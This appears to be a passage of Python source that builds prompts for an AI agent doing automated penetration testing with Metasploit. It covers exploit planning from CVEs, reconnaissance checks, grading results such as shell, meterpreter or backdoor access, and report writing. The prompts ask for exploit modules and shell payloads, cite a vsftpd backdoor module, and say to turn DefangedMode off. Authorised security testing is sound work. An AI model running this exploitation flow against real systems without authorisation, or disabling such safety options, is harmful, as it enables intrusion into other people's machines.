  "tool": "metasploit_exploit",
  "params": {{
    "module": "EXACT_MODULE_PATH_FROM_LIST_ABOVE",
    "target": "{cve.target}",
    "port": {cve.port},
    "payload": "appropriate_payload_for_target_os",
    "lport": 4444
  }},
  "rationale": "Exploitation strategy based on confirmed vulnerability",
  "expected_result": "Shell session or meterpreter access"
}}

EXPLOIT NOW - JSON ONLY:
"""

    # ==========================================================================
    # CHAIN OF THOUGHT ENHANCED PROMPTS
    # ==========================================================================

    @staticmethod
    def plan_exploitation_cot(
        cve: CVECandidate,
        available_modules: Optional[List[Dict]] = None,
        recon_results: str = "",
    ) -> str:
        """
        Generate CoT-enhanced exploitation planning prompt.

        Uses step-by-step reasoning to improve module selection accuracy.
        """
        # Get service requirements
        cve_req = PromptTemplates.get_cve_requirements(cve.cve_id)
        port_info = PromptTemplates.get_service_info(cve.port)

        service_context = f"""
PORT ANALYSIS:
- Target Port: {cve.port}
- Expected Service: {port_info.get('service', 'unknown')}
- Common Protocols: {', '.join(port_info.get('protocols', ['unknown']))}
"""

        if cve_req:
            service_context += f"""
CVE REQUIREMENTS FOR {cve.cve_id}:
- Required Services: {', '.join(cve_req.get('required_services', []))}
- Required Ports: {cve_req.get('required_ports', [])}
- Exploit Type: {cve_req.get('exploit_type', 'unknown')}
"""
            if cve_req.get('note'):
                service_context += f"- IMPORTANT: {cve_req['note']}\n"

        # Build module list
        module_context = ""
        if available_modules:
            module_context = "AVAILABLE EXPLOIT MODULES:\n"
            for mod in available_modules[:10]:
                mod_name = mod.get('name', mod.get('fullname', 'unknown'))
                mod_desc = mod.get('description', 'No description')[:100]
                module_context += f"  - {mod_name}: {mod_desc}\n"

        recon_context = ""
        if recon_results:
            recon_context = f"""
RECONNAISSANCE RESULTS:
{recon_results}
"""

        return f"""EXPLOITATION PLANNING WITH CHAIN OF THOUGHT REASONING

TARGET INFORMATION:
- CVE: {cve.cve_id}
- IP: {cve.target}
- Port: {cve.port}
- Service: {cve.service} {cve.version or ''}
- OS: {cve.os_info or 'Unknown'}
- CVSS: {cve.cvss_score or 'N/A'}
- Description: {cve.description or 'No description'}

{service_context}
{module_context}
{recon_context}

REQUIRED OUTPUT FORMAT (JSON):
{{
  "tool": "metasploit_exploit",
  "params": {{
    "module": "exact/module/path",
    "target": "{cve.target}",
    "port": {cve.port},
    "payload": "appropriate/payload",
    "lport": 4444
  }},
  "rationale": "reasoning summary",
  "expected_result": "expected outcome"
}}

Think through this exploitation planning problem step by step. Consider: Does this CVE apply to the detected service? Which module is the best match? What payload should be used for the target OS? What parameters are required? How confident are you in this plan?

<thinking>
[Your reasoning process - analyze the target, evaluate module options, consider payload selection, assess risks]
</thinking>

<answer>
[Provide the JSON object here]
</answer>

<confidence>
[0-100 score with brief justification]
</confidence>
"""

    @staticmethod
    def evaluate_result_cot(
        cve: CVECandidate,
        tool_name: str,
        tool_output: str,
        expected_result: str,
    ) -> str:
        """
        Generate CoT-enhanced result evaluation prompt.

        Uses structured reasoning to accurately classify exploitation results.
        """
        # Truncate long outputs
        truncated_output = tool_output[:4000] + "..." if len(tool_output) > 4000 else tool_output

        return f"""EXPLOITATION RESULT EVALUATION WITH CHAIN OF THOUGHT REASONING

CRITICAL GROUND TRUTH:
- If output shows "session X opened" or mentions new sessions created, verdict MUST be EXPLOITED or COMPROMISED
- Session creation is DEFINITIVE PROOF of successful exploitation - do not second-guess it
- Only analyze the ACCESS LEVEL (user vs root) if sessions exist

TARGET: {cve.get_target_string()}
CVE: {cve.cve_id}
SERVICE: {cve.service} {cve.version or ''}

TOOL USED: {tool_name}
EXPECTED RESULT: {expected_result}

TOOL OUTPUT:
{truncated_output}

VERDICT CLASSIFICATIONS:
- COMPROMISED: Full system access achieved (root/SYSTEM shell, meterpreter session)
- EXPLOITED: RCE achieved but possibly limited privileges
- CONFIRMED: Vulnerability detected but not exploited
- FALSE_POSITIVE: Target not vulnerable or patched
- INCONCLUSIVE: Unable to determine status

REQUIRED OUTPUT FORMAT (JSON):
{{
  "verdict": "VERDICT",
  "confidence": 0-100,
  "evidence": ["specific evidence from output"],
  "access_level": "NONE|USER|ROOT|SYSTEM|ADMIN",
  "persistence": "NONE|SHELL|METERPRETER|BACKDOOR"
}}

Carefully analyze the tool output. Look for session indicators, shell prompts, success/failure messages, and error conditions. Determine what actually happened and how confident you are in your assessment.

<thinking>
[Your analysis - what do you observe in the output? what does it indicate? what is your verdict and why?]
</thinking>

<answer>
[Provide the JSON object here]
</answer>

<confidence>
[0-100 score with justification based on evidence clarity]
</confidence>
"""

    @staticmethod
    def evaluate_reconnaissance_cot(
        cve: CVECandidate,
        tool_output: str,
    ) -> str:
        """
        Generate CoT-enhanced reconnaissance evaluation prompt.

        Analyzes scan results to determine service compatibility with CVE.
        """
        cve_req = PromptTemplates.get_cve_requirements(cve.cve_id)
        port_info = PromptTemplates.get_service_info(cve.port)

        requirements_context = ""
        if cve_req:
            requirements_context = f"""
CVE {cve.cve_id} EXPLOITATION REQUIREMENTS:
- Required Services: {', '.join(cve_req.get('required_services', []))}
- Expected Ports: {cve_req.get('required_ports', [])}
- Vulnerability Type: {cve_req.get('exploit_type', 'unknown')}
- Available Modules: {', '.join(cve_req.get('modules', []))}
"""
            if cve_req.get('note'):
                requirements_context += f"- CRITICAL NOTE: {cve_req['note']}\n"

        truncated_output = tool_output[:4000] + "..." if len(tool_output) > 4000 else tool_output

        return f"""RECONNAISSANCE ANALYSIS WITH CHAIN OF THOUGHT REASONING

TARGET: {cve.get_target_string()}
CVE: {cve.cve_id}
REPORTED SERVICE: {cve.service} {cve.version or ''}
EXPECTED SERVICE ON PORT {cve.port}: {port_info.get('service', 'unknown')}

{requirements_context}

SCAN OUTPUT:
{truncated_output}

REQUIRED OUTPUT FORMAT (JSON):
{{
  "detected_service": "actual service name from scan",
  "service_version": "detected version",
  "service_match": "YES|NO|PARTIAL|UNKNOWN",
  "proceed_to_exploit": "YES|NO|NEED_MORE_INFO",
  "recommended_action": "EXPLOIT|RECON|ALTERNATIVE|ABORT",
  "recommended_module": "module path if EXPLOIT, or null",
  "mismatch_reason": "explanation if service doesn't match",
  "evidence": ["service fingerprint", "version detection"],
  "confidence": 0-100
}}

Analyze the scan output to identify the actual service running. Determine if {cve.cve_id} applies to this service and version. Consider whether to proceed with exploitation, gather more information, or abort.

<thinking>
[Your analysis - what service is detected? does the CVE apply? what should we do next?]
</thinking>

<answer>
[Provide the JSON object here]
</answer>

<confidence>
[0-100 score based on evidence quality]
</confidence>
"""

    @staticmethod
    def generate_report_cot(results: List[dict]) -> str:
        """
        Generate CoT-enhanced report generation prompt.

        Uses structured reasoning to produce comprehensive assessment.
        """
        results_json = json.dumps(results, indent=2)

        return f"""PENETRATION TEST REPORT GENERATION WITH CHAIN OF THOUGHT REASONING

TEST RESULTS DATA:
{results_json}

Analyze the test results and generate a comprehensive penetration testing report. Consider the severity of findings, which systems were compromised, what attack patterns were successful, and what remediation steps are needed.

<thinking>
[Your analysis of the results - what were the key findings? what patterns do you see? what are the priorities?]
</thinking>

GENERATE A PROFESSIONAL REPORT WITH THESE SECTIONS:

1. EXECUTIVE SUMMARY
   - Overall findings count
   - Critical risk assessment
   - Key recommendations

2. COMPROMISED SYSTEMS (CRITICAL)
   - For each COMPROMISED/EXPLOITED finding:
     - CVE ID and severity
     - Target and access achieved
     - Attack path used
     - Business impact

3. CONFIRMED VULNERABILITIES
   - Vulnerabilities detected but not exploited
   - Potential risk if exploited
   - Recommended patches

4. FALSE POSITIVES
   - Scanner false positives identified
   - Reason for false positive determination

5. TECHNICAL DETAILS
   - Tools and modules used
   - Success/failure rates
   - Timeline of testing

6. REMEDIATION PRIORITIES
   - Immediate actions required
   - Short-term fixes
   - Long-term improvements

Format as professional markdown with clear sections and bullet points.
"""

    @staticmethod
    def get_cot_system_prompt() -> str:
        """Get the CoT-enabled system prompt."""
        return COT_SYSTEM_PROMPT

    @staticmethod
    def wrap_prompt_with_cot(prompt: str) -> str:
        """Add CoT reasoning instructions to any prompt."""
        return prompt + COT_TRIGGER


    @staticmethod
    def summarize_session(session_summary: dict) -> str:
        """Summarize RAG session prompt"""
        return f"""Analyze this penetration testing session and provide insights:

Session data:
- CVEs processed: {session_summary.get('total_cves', 0)}
- Exploited: {session_summary.get('exploited_count', 0)}
- Confirmed: {session_summary.get('confirmed_count', 0)}
- False Positives: {session_summary.get('false_positive_count', 0)}
- Tools used: {', '.join(session_summary.get('tools_used', []))}

Provide:
1. Pattern analysis (common false positives, effective tools)
2. Success rate by service type
3. Recommendations for future testing
4. Areas for improvement

Return markdown-formatted analysis.
"""

    @staticmethod
    def plan_exploitation_with_module_info(
        cve: "CVECandidate",
        module_details: list,
        recon_results: str = "",
    ) -> str:
        """
        Generate exploitation plan with ACTUAL module information from Metasploit.

        This is the key method for intelligent module selection - it provides
        the LLM with real data about what options each module requires.

        Args:
            cve: Target CVE candidate
            module_details: List of detailed module info dicts from ModuleInfoProvider
            recon_results: Optional reconnaissance results
        """
        # Build comprehensive module information
        module_context = ""
        if module_details:
            module_context = "AVAILABLE MODULES WITH DETAILED REQUIREMENTS:\n"
            module_context += "=" * 60 + "\n\n"

            for mod in module_details[:5]:
                mod_path = mod.get("full_path", mod.get("name", "unknown"))
                mod_desc = mod.get("description", "No description")

                module_context += f"MODULE: {mod_path}\n"
                module_context += f"Description: {mod_desc[:150]}...\n" if len(mod_desc) > 150 else f"Description: {mod_desc}\n"
                module_context += f"Rank: {mod.get('rank', 'unknown')}\n"

                # Platforms
                platforms = mod.get("platforms", [])
                if platforms:
                    module_context += f"Platforms: {', '.join(platforms[:5])}\n"

                # Required options - CRITICAL for LLM to know
                required = mod.get("required_options", [])
                if required:
                    module_context += f"REQUIRED OPTIONS: {', '.join(required)}\n"

                # All available options
                all_opts = mod.get("option_names", [])
                important_opts = [
                    o for o in all_opts
                    if o.upper() in ["RHOSTS", "RHOST", "RPORT", "PAYLOAD", "LHOST", "LPORT",
                                     "TARGETURI", "SSL", "SRVHOST", "FORCEEXPLOIT", "DEFANGEDMODE"]
                ]
                if important_opts:
                    module_context += f"Key Options: {', '.join(important_opts)}\n"

                # Safety options available
                has_force = mod.get("has_force_exploit", False)
                has_defang = mod.get("has_defanged_mode", False)
                safety_info = []
                if has_force:
                    safety_info.append("ForceExploit=YES")
                if has_defang:
                    safety_info.append("DefangedMode=YES (set to false)")
                if safety_info:
                    module_context += f"Safety Options: {', '.join(safety_info)}\n"

                # Compatible payloads - CRITICAL for correct payload selection
                payloads = mod.get("compatible_payloads", [])
                if payloads:
                    module_context += f"Compatible Payloads ({len(payloads)} total):\n"
                    for p in payloads[:8]:
                        module_context += f"  - {p}\n"
                else:
                    module_context += "Compatible Payloads: Module may have built-in payload\n"

                module_context += "\n" + "-" * 40 + "\n\n"

            module_context += """
CRITICAL SELECTION RULES:
1. ONLY use options that exist in the module's "Key Options" list
2. Do NOT set ForceExploit if not listed in Safety Options
3. Do NOT set DefangedMode if not listed in Safety Options
4. ONLY use payloads from the "Compatible Payloads" list
5. If module has no compatible payloads listed, it may have a built-in payload
"""
        else:
            module_context = """
NO MODULES WITH DETAILED INFO AVAILABLE.
Recommend running nmap_scan for service identification first.
"""

        # Get service requirements
        cve_req = PromptTemplates.get_cve_requirements(cve.cve_id)
        port_info = PromptTemplates.get_service_info(cve.port)

        service_context = ""
        if cve_req:
            service_context = f"""
CVE SERVICE REQUIREMENTS:
- Required Services: {', '.join(cve_req.get('required_services', []))}
- Required Ports: {cve_req.get('required_ports', [])}
- Exploit Type: {cve_req.get('exploit_type', 'unknown')}
"""
            if cve_req.get('note'):
                service_context += f"- IMPORTANT: {cve_req['note']}\n"

        recon_context = ""
        if recon_results:
            recon_context = f"""
RECONNAISSANCE RESULTS:
{recon_results}
"""

        return f"""INTELLIGENT EXPLOITATION PLANNING for CVE {cve.cve_id}

You have been provided with ACTUAL MODULE INFORMATION from Metasploit.
Use this data to select the correct module, options, and payload.

TARGET:
- IP: {cve.target}
- Port: {cve.port}
- Reported Service: {cve.service} {cve.version or ''}
- OS: {cve.os_info or 'Unknown'}

{service_context}
{recon_context}
{module_context}

RESPONSE FORMAT:
You MUST respond with ONLY a JSON object. No explanations before or after.

CORRECT RESPONSE EXAMPLE:
{{
  "tool": "metasploit_exploit",
  "params": {{
    "module": "exploit/unix/ftp/vsftpd_234_backdoor",
    "target": "{cve.target}",
    "port": {cve.port},
    "payload": "cmd/unix/interact"
  }},
  "rationale": "Selected module matches CVE and service, using compatible payload",
  "expected_result": "Interactive shell session"
}}

RULES FOR params:
1. "module" - Use EXACT path from the modules above
2. "target" - Use {cve.target}
3. "port" - Use {cve.port}
4. "payload" - MUST be from the Compatible Payloads list for your chosen module
5. Only include options that the module actually supports (check Key Options)
6. Do NOT include ForceExploit or DefangedMode unless module supports them

JSON RESPONSE ONLY:
"""
